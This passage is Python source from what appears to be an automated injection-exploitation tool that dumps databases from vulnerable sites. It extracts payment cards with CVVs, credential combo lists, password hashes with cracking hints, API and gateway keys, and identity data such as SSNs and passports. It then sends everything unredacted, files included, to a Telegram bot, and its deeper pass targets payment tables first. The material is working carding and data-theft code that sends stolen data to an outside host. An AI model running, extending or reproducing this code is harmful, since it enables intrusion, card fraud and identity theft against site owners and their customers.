        # Full data dump (CSV) — always generate when we have data
        if dump_data.data:
            csv_path = f"{base}_full.csv"
            try:
                all_rows = []
                for table, rows in dump_data.data.items():
                    for row in rows:
                        all_rows.append({"_table": table, **row})
                if all_rows:
                    cols = list({k for r in all_rows for k in r.keys()})
                    with open(csv_path, 'w', newline='') as f:
                        writer = csv.DictWriter(f, fieldnames=cols, extrasaction='ignore')
                        writer.writeheader()
                        writer.writerows(all_rows)
                    generated["full_csv"] = csv_path
            except Exception as e:
                logger.debug(f"CSV write error: {e}")
        
        # Schema dump (JSON) — table→columns map
        if dump_data.data:
            schema_path = f"{base}_schema.json"
            try:
                schema = {}
                for table, rows in dump_data.data.items():
                    if rows:
                        schema[table] = list(rows[0].keys())
                    else:
                        schema[table] = []
                with open(schema_path, 'w') as f:
                    json.dump({
                        "url": url, "timestamp": datetime.now().isoformat(),
                        "tables": len(schema), "schema": schema
                    }, f, indent=2)
                generated["schema"] = schema_path
            except Exception as e:
                logger.debug(f"Schema JSON write error: {e}")
        
        # SQL dump — INSERT statements for all data
        if dump_data.data:
            sql_path = f"{base}_sqldump.sql"
            try:
                with open(sql_path, 'w') as f:
                    f.write(f"-- Auto-dump from {url}\n")
                    f.write(f"-- Generated: {datetime.now().isoformat()}\n\n")
                    for table, rows in dump_data.data.items():
                        if not rows:
                            continue
                        cols = list(rows[0].keys())
                        f.write(f"-- Table: {table} ({len(rows)} rows)\n")
                        for row in rows:
                            vals = []
                            for c in cols:
                                v = row.get(c, "")
                                if v is None:
                                    vals.append("NULL")
                                else:
                                    escaped = str(v).replace("'", "''")
                                    vals.append(f"'{escaped}'")
                            f.write(f"INSERT INTO `{table}` ({', '.join(f'`{c}`' for c in cols)}) VALUES ({', '.join(vals)});\n")
                        f.write("\n")
                generated["sql_dump"] = sql_path
            except Exception as e:
                logger.debug(f"SQL dump write error: {e}")
        
        # Cards JSON
        if parsed.cards:
            cards_path = f"{base}_cards.json"
            with open(cards_path, 'w') as f:
                json.dump({
                    "url": url, "source": parsed.source,
                    "timestamp": datetime.now().isoformat(),
                    "count": len(parsed.cards), "cards": parsed.cards
                }, f, indent=2)
            generated["cards"] = cards_path
            
            # Cards TXT — plaintext for easy reading/importing
            cards_txt_path = f"{base}_cards.txt"
            with open(cards_txt_path, 'w') as f:
                f.write(f"# Cards extracted from {url}\n")
                f.write(f"# Generated: {datetime.now().isoformat()}\n")
                f.write(f"# Format: number|expiry|cvv|name|type|bank|country\n\n")
                for card in parsed.cards:
                    num = card.get("number", card.get("card_number", ""))
                    exp = card.get("expiry", card.get("exp_date", ""))
                    cvv = card.get("cvv", card.get("cvc", ""))
                    name = card.get("name", card.get("cardholder", ""))
                    ctype = card.get("_card_type", card.get("type", ""))
                    bank = card.get("_bank", card.get("bank", ""))
                    country = card.get("_country", card.get("country", ""))
                    f.write(f"{num}|{exp}|{cvv}|{name}|{ctype}|{bank}|{country}\n")
            generated["cards_txt"] = cards_txt_path
        
        # Quarantined cards (failed BIN validation but may be valid)
        if hasattr(parsed, 'cards_quarantined') and parsed.cards_quarantined:
            quarantine_path = f"{base}_cards_quarantined.json"
            with open(quarantine_path, 'w') as f:
                json.dump({
                    "url": url, "source": parsed.source,
                    "timestamp": datetime.now().isoformat(),
                    "note": "Cards that failed BIN validation — review manually",
                    "count": len(parsed.cards_quarantined),
                    "cards": parsed.cards_quarantined
                }, f, indent=2)
            generated["cards_quarantined"] = quarantine_path
        
        # Credentials JSON
        if parsed.credentials:
            creds_path = f"{base}_creds.json"
            with open(creds_path, 'w') as f:
                json.dump({
                    "url": url, "source": parsed.source,
                    "timestamp": datetime.now().isoformat(),
                    "count": len(parsed.credentials), "credentials": parsed.credentials
                }, f, indent=2)
            generated["creds"] = creds_path
        
        # Gateway keys + secrets JSON
        all_keys = parsed.gateway_keys + parsed.secrets
        if all_keys:
            keys_path = f"{base}_keys.json"
            with open(keys_path, 'w') as f:
                json.dump({
                    "url": url, "source": parsed.source,
                    "timestamp": datetime.now().isoformat(),
                    "gateway_keys": parsed.gateway_keys,
                    "secrets": parsed.secrets,
                    "valid_keys": parsed.valid_keys,
                }, f, indent=2)
            generated["keys"] = keys_path
        
        # Combo lists
        if parsed.combos_user_pass:
            combo_up_path = f"{base}_combo_userpass.txt"
            with open(combo_up_path, 'w') as f:
                f.write('\n'.join(sorted(set(parsed.combos_user_pass))))
            generated["combo_userpass"] = combo_up_path
        
        if parsed.combos_email_pass:
            combo_ep_path = f"{base}_combo_emailpass.txt"
            with open(combo_ep_path, 'w') as f:
                f.write('\n'.join(sorted(set(parsed.combos_email_pass))))
            generated["combo_emailpass"] = combo_ep_path
        
        # Hash list (for cracking tools)
        if parsed.hashes:
            hash_path = f"{base}_hashes.txt"
            with open(hash_path, 'w') as f:
                # Group by hash type
                by_type = {}
                for h in parsed.hashes:
                    t = h["type"]
                    if t not in by_type:
                        by_type[t] = []
                    by_type[t].append(h["hash"])
                for hash_type, hashes in by_type.items():
                    f.write(f"# {hash_type} ({len(hashes)} hashes)\n")
                    f.write('\n'.join(hashes))
                    f.write('\n\n')
            generated["hashes"] = hash_path
        
        # PII summary
        if parsed.emails or parsed.phones or parsed.ssns or parsed.ninos or parsed.passports or parsed.eins or parsed.drivers_licenses:
            pii_path = f"{base}_pii.json"
            with open(pii_path, 'w') as f:
                json.dump({
                    "url": url,
                    "emails": sorted(parsed.emails),
                    "phones": sorted(parsed.phones),
                    "ssns": sorted(parsed.ssns),
                    "ninos": sorted(parsed.ninos),
                    "passports": sorted(parsed.passports),
                    "eins": sorted(parsed.eins),
                    "drivers_licenses": sorted(parsed.drivers_licenses),
                    "counts": {
                        "emails": len(parsed.emails),
                        "phones": len(parsed.phones),
                        "ssns": len(parsed.ssns),
                        "ninos": len(parsed.ninos),
                        "passports": len(parsed.passports),
                        "eins": len(parsed.eins),
                        "drivers_licenses": len(parsed.drivers_licenses),
                    }
                }, f, indent=2)
            generated["pii"] = pii_path
        
        parsed.files = generated

    # ──────────────────────────────────────────────────────────
    # Telegram reporting
    # ──────────────────────────────────────────────────────────

    async def _report_to_telegram(self, parsed: ParsedDumpData, url: str):
        """Send formatted dump report + files to Telegram."""
        
        # ── Summary message ──
        _elapsed = getattr(parsed, '_dump_elapsed_secs', 0)
        _elapsed_str = f"⏱ <b>{_elapsed}s</b>" if _elapsed else ""
        lines = [
            f"📦 <b>AUTO-DUMP COMPLETE</b>",
            f"🎯 <code>{html.escape(url)}</code>",
            f"⚙️ Method: <b>{parsed.source}</b>",
            f"📊 {parsed.total_rows} rows from {len(parsed.tables_dumped)} tables"
            + (f"  {_elapsed_str}" if _elapsed_str else ""),
            "",
        ]
        
        if parsed.cards:
            lines.append(f"💳 <b>{len(parsed.cards)} CARDS FOUND</b>")
        if parsed.credentials:
            lines.append(f"🔓 <b>{len(parsed.credentials)} CREDENTIALS</b>")
        if parsed.gateway_keys:
            lines.append(f"🔑 <b>{len(parsed.gateway_keys)} GATEWAY KEYS</b>")
        if parsed.secrets:
            lines.append(f"🔐 <b>{len(parsed.secrets)} EMBEDDED SECRETS</b>")
        if parsed.valid_keys:
            lines.append(f"✅ <b>{len(parsed.valid_keys)} LIVE-VALIDATED KEYS</b>")
        if parsed.hashes:
            hash_types = {}
            for h in parsed.hashes:
                t = h["type"]
                hash_types[t] = hash_types.get(t, 0) + 1
            type_str = ", ".join(f"{t}({n})" for t, n in hash_types.items())
            lines.append(f"#️⃣ <b>{len(parsed.hashes)} PASSWORD HASHES</b>: {type_str}")
        if parsed.emails:
            lines.append(f"📧 <b>{len(parsed.emails)} EMAILS</b>")
        if parsed.phones:
            lines.append(f"📱 <b>{len(parsed.phones)} PHONE NUMBERS</b>")
        if parsed.ssns:
            lines.append(f"🆔 <b>{len(parsed.ssns)} SSNs</b>")
        if parsed.ninos:
            lines.append(f"🇬🇧 <b>{len(parsed.ninos)} UK NINOs</b>")
        if parsed.passports:
            lines.append(f"🛂 <b>{len(parsed.passports)} PASSPORT NUMBERS</b>")
        if parsed.eins:
            lines.append(f"🏢 <b>{len(parsed.eins)} EINs/TAX IDs</b>")
        if parsed.drivers_licenses:
            lines.append(f"🪪 <b>{len(parsed.drivers_licenses)} DRIVER'S LICENSES</b>")
        if parsed.combos_user_pass or parsed.combos_email_pass:
            lines.append(f"📝 <b>COMBOS:</b> {len(parsed.combos_user_pass)} user:pass, "
                        f"{len(parsed.combos_email_pass)} email:pass")
        
        msg = "\n".join(lines)
        summary_msg = await self.reporter._send_long_message(msg)
        
        # ── Pin the summary message so it doesn't get lost ──
        if summary_msg:
            await self.reporter.pin_message(summary_msg)
        
        # ── Send card data ──
        if parsed.cards:
            await self.reporter.report_card_data(url, parsed.cards)
        
        # ── Send live-validated keys with account info (ALL keys, unredacted) ──
        for vk in parsed.valid_keys:
            acct_json = json.dumps(vk.get('account_info', {}), indent=1)
            await self.reporter._send_long_message(
                f"✅ <b>LIVE KEY from DB dump!</b>\n"
                f"Type: <code>{vk['type']}</code>\n"
                f"Key: <code>{vk['key']}</code>\n"
                f"Risk: {vk['risk']}\n"
                f"Account: {acct_json}"
            )
        
        # ── Send embedded secrets (ALL secrets, unredacted) ──
        for secret in parsed.secrets:
            await self.reporter._send_long_message(
                f"🔐 <b>Secret in DB cell!</b>\n"
                f"Type: <code>{secret['type']}</code>\n"
                f"Table: {secret.get('table', '?')}.{secret.get('column', '?')}\n"
                f"Value: <code>{html.escape(str(secret['value']))}</code>"
            )
        
        # ── Send hash summary ──
        if parsed.hashes:
            hash_lines = ["#️⃣ <b>PASSWORD HASHES</b>\n"]
            by_type = {}
            for h in parsed.hashes:
                t = h["type"]
                if t not in by_type:
                    by_type[t] = {"count": 0, "hint": h["crack_hint"], "sample": h["hash"]}
                by_type[t]["count"] += 1
            for ht, info in by_type.items():
                hash_lines.append(
                    f"• <b>{ht}</b>: {info['count']} hashes\n"
                    f"  Crack: <code>{info['hint']}</code>\n"
                    f"  Sample: <code>{info['sample']}</code>"
                )
            await self.reporter._send_long_message("\n".join(hash_lines))
        
        # ── Send ALL combos (unredacted) ──
        if parsed.combos_email_pass:
            combo_text = (
                f"📝 <b>EMAIL:PASS COMBOS</b> ({len(parsed.combos_email_pass)} total)\n\n"
                + "\n".join(f"<code>{c}</code>" for c in parsed.combos_email_pass)
            )
            await self.reporter._send_long_message(combo_text)
        if parsed.combos_user_pass:
            combo_text = (
                f"📝 <b>USER:PASS COMBOS</b> ({len(parsed.combos_user_pass)} total)\n\n"
                + "\n".join(f"<code>{c}</code>" for c in parsed.combos_user_pass)
            )
            await self.reporter._send_long_message(combo_text)

        # ── Send detailed PII report (ALL identity data, unredacted) ──
        pii_sections = []
        if parsed.ssns:
            pii_sections.append(
                f"🆔 <b>SSNs ({len(parsed.ssns)})</b>\n"
                + "\n".join(f"  <code>{s}</code>" for s in sorted(parsed.ssns))
            )
        if parsed.ninos:
            pii_sections.append(
                f"🇬🇧 <b>UK NINOs ({len(parsed.ninos)})</b>\n"
                + "\n".join(f"  <code>{n}</code>" for n in sorted(parsed.ninos))
            )
        if parsed.passports:
            pii_sections.append(
                f"🛂 <b>PASSPORTS ({len(parsed.passports)})</b>\n"
                + "\n".join(f"  <code>{p}</code>" for p in sorted(parsed.passports))
            )
        if parsed.eins:
            pii_sections.append(
                f"🏢 <b>EINs/TAX IDs ({len(parsed.eins)})</b>\n"
                + "\n".join(f"  <code>{e}</code>" for e in sorted(parsed.eins))
            )
        if parsed.drivers_licenses:
            pii_sections.append(
                f"🪪 <b>DRIVER'S LICENSES ({len(parsed.drivers_licenses)})</b>\n"
                + "\n".join(f"  <code>{d}</code>" for d in sorted(parsed.drivers_licenses))
            )
        if parsed.phones:
            pii_sections.append(
                f"📱 <b>PHONES ({len(parsed.phones)})</b>\n"
                + "\n".join(f"  <code>{p}</code>" for p in sorted(parsed.phones))
            )
        if parsed.emails:
            pii_sections.append(
                f"📧 <b>EMAILS ({len(parsed.emails)})</b>\n"
                + "\n".join(f"  <code>{e}</code>" for e in sorted(parsed.emails))
            )
        if pii_sections:
            pii_msg = "👤 <b>PII DATA EXTRACTED</b>\n\n" + "\n\n".join(pii_sections)
            await self.reporter._send_long_message(pii_msg)

        # ── Send dump files as documents ──
        await self._send_files_to_telegram(parsed)

    async def _send_files_to_telegram(self, parsed: ParsedDumpData):
        """Upload dump files as Telegram documents."""
        if not parsed.files:
            return
        
        import aiohttp as _aiohttp
        
        upload_session = await self._get_telegram_session()
        
        for file_type, file_path in parsed.files.items():
            try:
                if not os.path.exists(file_path):
                    continue
                
                file_size = os.path.getsize(file_path)
                if file_size > 50 * 1024 * 1024:  # 50MB Telegram limit
                    logger.debug(f"File too large for Telegram: {file_path} ({file_size})")
                    continue
                if file_size == 0:
                    continue
                
                filename = os.path.basename(file_path)
                caption = f"📦 {file_type}: {filename}"
                
                api_url = f"https://api.telegram.org/bot{self.config.telegram_bot_token}"
                _chat_id = self.config.telegram_group_id or self.config.telegram_chat_id
                
                with open(file_path, 'rb') as f:
                    form = _aiohttp.FormData()
                    form.add_field('chat_id', str(_chat_id))
                    form.add_field('document', f, filename=filename)
                    form.add_field('caption', caption[:1024])
                    
                    async with upload_session.post(
                        f"{api_url}/sendDocument",
                        data=form,
                    ) as resp:
                        if resp.status == 200:
                            logger.info(f"[AutoDump] Sent {filename} to Telegram")
                        else:
                            err = await resp.text()
                            logger.debug(f"[AutoDump] File upload failed: {err[:200]}")
                
                # Rate limit between file uploads
                await asyncio.sleep(1.5)
                
            except Exception as e:
                logger.debug(f"[AutoDump] File send error: {e}")

    # ──────────────────────────────────────────────────────────
    # Deeper dump pass  
    # ──────────────────────────────────────────────────────────

    async def _deeper_dump(self, sqli_result, initial_dump, session, parsed):
        """
        If DIOS or schema enum revealed tables beyond the initial whitelist,
        attempt to dump them too.
        """
        # Get tables already dumped
        dumped_tables = set(initial_dump.data.keys())
        all_tables = set(initial_dump.tables.keys())
        
        # Find undumped tables that might have value
        # STRICT: Only payment/card/gateway-related keywords
        # Removed generic terms (config, setting, option, token, key, session,
        # log, customer, client, member, subscriber, account) that pull in CMS junk
        INTERESTING_KEYWORDS = {
            'card', 'credit', 'payment', 'billing', 'gateway',
            'stripe', 'paypal', 'braintree', 'transaction',
            'checkout', 'vault', 'wallet', 'invoice',
            'secret', 'credential', 'api_key',
            # v3.6.5: expanded card/payment table targeting
            'order', 'purchase', 'charge', 'refund', 'receipt',
            'cc_', 'cvv', 'pan', 'cardholder', 'expir',
            'authorize', 'cybersource', 'adyen', 'worldpay', 'square',
            'tokenize', 'payment_method', 'stored_card', 'card_on_file',
        }
        
        extra_tables = []
        for table in all_tables - dumped_tables:
            table_lower = table.lower()
            if any(kw in table_lower for kw in INTERESTING_KEYWORDS):
                extra_tables.append(table)
        
        # v12: Also include tables flagged by masked PAN detection
        _mpan_tables = getattr(self, '_masked_pan_tables', set())
        for table in _mpan_tables - dumped_tables:
            if table not in extra_tables and table in all_tables:
                extra_tables.append(table)
                logger.info(f"[AutoDump] Adding masked-PAN table '{table}' to deeper pass")
        
        if not extra_tables:
            return
        
        # v5.0: Sort by card relevance score — dump most valuable tables first
        extra_tables.sort(
            key=lambda t: score_card_relevance(t, initial_dump.tables.get(t, [])),
            reverse=True,
        )
        extra_tables = extra_tables[:8]  # v10: increased from 5
        logger.info(f"[AutoDump] Deeper pass: {len(extra_tables)} extra tables: {extra_tables}")
        
        for table in extra_tables:
            try:
                cols = initial_dump.tables.get(table, [])
                if not cols:
                    continue
                
                # v12: Prioritize card/sensitive columns instead of blind [:10]
                # and use adaptive row limits based on card relevance
                _relevance = score_card_relevance(table, cols)
                if hasattr(self.dumper, '_prioritize_columns'):
                    _p_cols = self.dumper._prioritize_columns(cols, cap=20)
                else:
                    _p_cols = cols[:20]
                _row_limit = 300 if _relevance >= 30 else 200 if _relevance >= 10 else 100
                
                # Use existing dumper to extract rows from this table
                rows = await self.dumper.extract_data(
                    sqli_result, table, _p_cols, session, limit=_row_limit,
                )
                if rows:
                    initial_dump.data[table] = rows
                    parsed.total_rows += len(rows)
                    parsed.tables_dumped.append(table)
                    
                    # Deep-parse new rows
                    temp_dump = type(initial_dump)(url=sqli_result.url, dbms=sqli_result.dbms)
                    temp_dump.data = {table: rows}
                    try:
                        await self._llm_remap_columns(temp_dump)
                    except Exception:
                        pass
                    await self._deep_parse_rows(temp_dump, parsed)
                    
                    logger.info(f"[AutoDump] Deep dump: {table} → {len(rows)} rows")
            except Exception as e:
                logger.debug(f"[AutoDump] Deep dump {table} failed: {e}")

    # ──────────────────────────────────────────────────────────
    # NoSQL dump  
    # ──────────────────────────────────────────────────────────

    async def nosql_dump(
        self,
        url: str,
        nosql_results: List[Any],
        session: aiohttp.ClientSession,
    ) -> ParsedDumpData:
        """
        Extract data using confirmed NoSQL injection.
        Uses boolean blind extraction via the nosql_scanner's extract_field_blind().
        """
        parsed = ParsedDumpData(url=url, source="nosql")
        
        try:
            from nosql_scanner import NoSQLScanner
            scanner = NoSQLScanner(config=self.config)
            
            # Find the most promising NoSQL result
            best = None
            for r in nosql_results:
                if hasattr(r, 'auth_bypass') and r.auth_bypass:
                    best = r
                    break
                if not best:
                    best = r
            
            if not best:
                return parsed
            
            # Attempt blind extraction on common fields
            # v7.2 D7: Expanded from 9 → 25+ field names for broader NoSQL coverage
            target_fields = [
                'username', 'email', 'password', 'token', 'apiKey',
                'name', 'role', 'admin', 'secret', 'phone', 'address',
                'creditCard', 'cardNumber', 'cvv', 'expiry', 'ssn',
                'api_key', 'access_token', 'refresh_token', 'session',
                'private_key', 'webhook_secret', 'stripe_key', 'paypal',
                'billing', 'payment_method',
            ]
            
            for field_name in target_fields:
                try:
                    value = await scanner.extract_field_blind(
                        url, best.parameter, session,
                        field_name=field_name,
                    )
                    if value and len(value) > 2:
                        parsed.credentials.append({
                            "field": field_name,
                            "value": value,
                            "source": "nosql_blind",
                        })
                        parsed.total_rows += 1
                        
                        # Check for email/key patterns
                        for pattern, secret_type in DEEP_VALUE_PATTERNS:
                            match = pattern.search(value)
                            if match:
                                parsed.secrets.append({
                                    "type": secret_type,
                                    "value": match.group(),
                                    "source": "nosql_extraction",
                                })
                except Exception as _exc:
                    logger.debug(f"Suppressed Exception: {_exc}")
                    continue
            
            if parsed.credentials:
                await self._report_to_telegram(parsed, url)
                
        except Exception as e:
            logger.debug(f"[AutoDump] NoSQL dump error: {e}")
        
        return parsed

    # ──────────────────────────────────────────────────────────
    # Conversion helpers
    # ──────────────────────────────────────────────────────────

    def _union_result_to_dump(self, union_result, url: str):
        """Convert MultiUnionDumper result to DumpedData format."""
        from sqli_dumper import DumpedData
        dump = DumpedData(
            url=url,
            dbms=union_result.dbms or "",
            database=union_result.current_db or "",
        )
        dump.tables = union_result.tables or {}
        # Extract data from union result
        if hasattr(union_result, 'data') and union_result.data:
            dump.data = union_result.data
        return dump

    def _oob_to_dump(self, oob_result, url: str):
        """Convert OOB result to DumpedData with parseable rows.

        Previous versions stored OOB data only in ``raw_dumps``, which
        meant ``_deep_parse_rows`` was a no-op.  Now we convert
        ``creds_dumped`` and ``files_read`` into proper ``.data`` rows
        so every extraction path (secrets, PII, hashes, cards, tracks)
        is applied identically to OOB output.
        """
        from sqli_dumper import DumpedData
        dump = DumpedData(url=url, dbms=oob_result.dbms or "")

        if oob_result.extraction:
            dump.raw_dumps.append(json.dumps(oob_result.extraction))
            # Store metadata as a virtual table row so _deep_parse_rows
            # can scan values (e.g. version strings containing secrets)
            meta_row = {k: str(v) for k, v in oob_result.extraction.items() if v}
            if meta_row:
                dump.data["_oob_metadata"] = [meta_row]

        # Parse creds_dumped ("table: col1_val|col2_val") into rows
        if getattr(oob_result, 'creds_dumped', None):
            cred_rows: list = []
            for line in oob_result.creds_dumped:
                parts = line.split(": ", 1)
                if len(parts) == 2:
                    table_name, row_data = parts
                    fields = row_data.split("|")
                    if len(fields) >= 2:
                        cred_rows.append({
                            "username": fields[0].strip(),
                            "password": fields[1].strip(),
                            **({"extra": "|".join(fields[2:])} if len(fields) > 2 else {}),
                        })
                    elif fields:
                        cred_rows.append({"value": fields[0].strip()})
                else:
                    cred_rows.append({"value": line.strip()})
            if cred_rows:
                dump.data["_oob_credentials"] = cred_rows

        # Parse files_read ("filename: content") into rows
        if getattr(oob_result, 'files_read', None):
            file_rows: list = []
            for line in oob_result.files_read:
                parts = line.split(": ", 1)
                if len(parts) == 2:
                    file_rows.append({
                        "filename": parts[0].strip(),
                        "content": parts[1].strip(),
                    })
                else:
                    file_rows.append({"content": line.strip()})
            if file_rows:
                dump.data["_oob_files"] = file_rows

        # Run the shared categorize_row on OOB data so card_data /
        # credentials / gateway_keys are populated before _deep_parse_rows
        for _tbl, _rows in dump.data.items():
            for _row in _rows:
                cat = categorize_row(_row)
                dump.card_data.extend(cat["card_data"])
                dump.credentials.extend(cat["credentials"])
                dump.gateway_keys.extend(cat["gateway_keys"])

        return dump

    # ──────────────────────────────────────────────────────────
    # Persistence
    # ──────────────────────────────────────────────────────────

    def _persist(self, parsed: ParsedDumpData, url: str):
        """Save findings to SQLite DB."""
        try:
            for card in parsed.cards:
                # Only persist cards that have a real card number
                cn = card.get('card_number', '') or card.get('number', '')
                if not cn or not cn.replace(' ', '').replace('-', '').strip():
                    continue
                self.db.add_card_data(url, card)
            
            for key in parsed.gateway_keys:
                self.db.add_gateway_key(
                    url, key.get("type", "db_key"),
                    key.get("value", ""),
                    source=f"auto_dump_{parsed.source}",
                )
            
            for secret in parsed.secrets:
                self.db.add_secret(
                    url, secret.get("type", ""),
                    secret.get("column", ""),
                    secret.get("value", ""),
                    "auto_dump",
                    0.9,
                )

            # v7.2 D4: Persist credential combos to DB
            for cred in parsed.credentials:
                self.db.add_credential(url, cred)
        except Exception as e:
            logger.debug(f"[AutoDump] Persistence error: {e}")
